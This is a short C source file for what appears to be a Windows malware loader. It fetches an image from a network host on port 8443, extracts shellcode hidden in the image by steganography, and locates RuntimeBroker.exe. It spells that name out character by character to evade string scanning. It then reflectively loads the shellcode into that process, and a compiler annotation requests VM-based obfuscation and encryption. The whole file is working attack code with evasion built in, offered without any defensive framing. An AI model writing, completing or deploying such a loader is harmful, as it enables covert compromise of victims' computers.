#include <stdio.h>
#include "execute/Steganography.h"
#include "execute/injector.h"
#include "Utils/obfuscate.h"
__attribute__((annotate("obf: vm(hardened=1,useAES=1,regEncrypt=1)")))

int main(){
    ImageInfo image = GetImage(L"192.168.0.104", 8443);
    if(image.ImageBlob.empty()){
        return 1;
    }

    ImageInfo result = ExtractShellCode(image.ImageBlob);
    if(result.shellcode.empty()){
        return 1;
    }

 
    wchar_t targetName[18];
    targetName[0]  = L'R';
    targetName[1]  = L'u';
    targetName[2]  = L'n';
    targetName[3]  = L't';
    targetName[4]  = L'i';
    targetName[5]  = L'm';
    targetName[6]  = L'e';
    targetName[7]  = L'B';
    targetName[8]  = L'r';
    targetName[9]  = L'o';
    targetName[10] = L'k';
    targetName[11] = L'e';
    targetName[12] = L'r';
    targetName[13] = L'.';
    targetName[14] = L'e';
    targetName[15] = L'x';
    targetName[16] = L'e';
    targetName[17] = L'\0'; // Терминатор строки

    DWORD targetPid = GetPidByName(targetName);
    if (targetPid == 0) {
        return 1;
    }

    DWORD exitCode = 0;
    
    HMODULE hMod = LoadLibraryR(result.shellcode, targetPid, &exitCode);
    if(!hMod){
        return 1;
    }
    
    return 0;
}